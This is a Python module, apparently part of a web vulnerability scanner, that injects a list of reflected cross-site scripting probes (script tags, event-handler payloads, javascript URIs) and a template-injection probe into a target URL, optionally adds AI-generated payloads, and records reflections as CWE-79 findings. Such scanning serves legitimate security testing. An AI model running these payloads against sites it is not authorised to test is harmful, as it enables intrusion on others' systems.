# vuln/xss.py — Cross-Site Scripting
import time

from vuln.base import TestadorBase, Resultado, payload_seguro, montar_sessao

payloads_base = [
    {"valor": "<script>alert(1)</script>", "tecnica": "tag script"},
    {"valor": "\"><script>alert(1)</script>", "tecnica": "quebra atributo"},
    {"valor": "'><script>alert(1)</script>", "tecnica": "quebra atributo simples"},
    {"valor": "<img src=x onerror=alert(1)>", "tecnica": "img onerror"},
    {"valor": "<svg/onload=alert(1)>", "tecnica": "svg onload"},
    {"valor": "<body onload=alert(1)>", "tecnica": "body onload"},
    {"valor": "<iframe src=javascript:alert(1)>", "tecnica": "iframe javascript"},
    {"valor": "javascript:alert(1)", "tecnica": "javascript URI"},
    {"valor": "<details open ontoggle=alert(1)>", "tecnica": "details ontoggle"},
    {"valor": "<input autofocus onfocus=alert(1)>", "tecnica": "input onfocus"},
    {"valor": "<marquee onstart=alert(1)>", "tecnica": "marquee onstart"},
    {"valor": "<video><source onerror=alert(1)>", "tecnica": "video source onerror"},
    {"valor": "{{7*7}}", "tecnica": "SSTI leve (probe)"},
]


class TestadorXSS(TestadorBase):
    tipo = "XSS"
    cwe = "CWE-79"
    severidade = "MID"
    payloads_base = payloads_base

    def testar(self, url, baseline, usar_ia=True):
        resultados = []
        payloads = list(self.payloads_base)
        if usar_ia:
            ia = self._pedir_payloads_ia(url, "xss")
            vistos = {p["valor"] for p in payloads}
            for p in ia:
                v = p.get("valor", "")
                if v and v not in vistos:
                    payloads.append({"valor": v, "tecnica": p.get("tecnica", "ia")})
                    vistos.add(v)

        total = len(payloads)
        for i, p in enumerate(payloads, 1):
            valor = p["valor"]
            tecnica = p.get("tecnica", "")
            if not payload_seguro(valor):
                self._imprimir(i, total, tecnica, False)
                continue

            test_url = self._injetar(url, valor)
            try:
                resp, dt = self._fazer_requisicao(test_url)
            except Exception:
                self._imprimir(i, total, tecnica, False)
                continue

            corpo = resp.text or ""
            funcionou = False
            evidencia = ""
            score = 0

            # Caso especial: {{7*7}} → espera "49"
            if valor == "{{7*7}}":
                if "49" in corpo and (baseline is None or "49" not in baseline.body_sample):
                    funcionou = True
                    evidencia = "Probe SSTI: '49' presente na resposta"
                    score = 85
            else:
                # Reflexão literal E ausente no baseline
                if valor in corpo and (baseline is None or valor not in baseline.body_sample):
                    funcionou = True
                    evidencia = f"Payload refletido em {test_url} (HTTP {resp.status_code})"
                    score = self._score_final(resp, baseline, dt, self.cwe, corpo)
                    score = max(score, 75)

            self._imprimir(i, total, tecnica, funcionou, score if funcionou else None)

            if funcionou:
                resultados.append(Resultado(
                    tipo=self.tipo, payload=valor, tecnica=tecnica,
                    funcionou=True, score=score, evidencia=evidencia,
                    url_testada=test_url, status_http=resp.status_code,
                    tempo_ms=int(dt * 1000), cwe=self.cwe, severidade=self.severidade,
                ))
            time.sleep(0.25)
        return resultados


if __name__ == "__main__":
    import sys
    from vuln.base import Baseline, montar_sessao
    url = sys.argv[1] if len(sys.argv) > 1 else input("URL: ")
    s = montar_sessao()
    b = Baseline.capturar(s, url)
    for r in TestadorXSS(s).testar(url, b, usar_ia=False):
        print(r)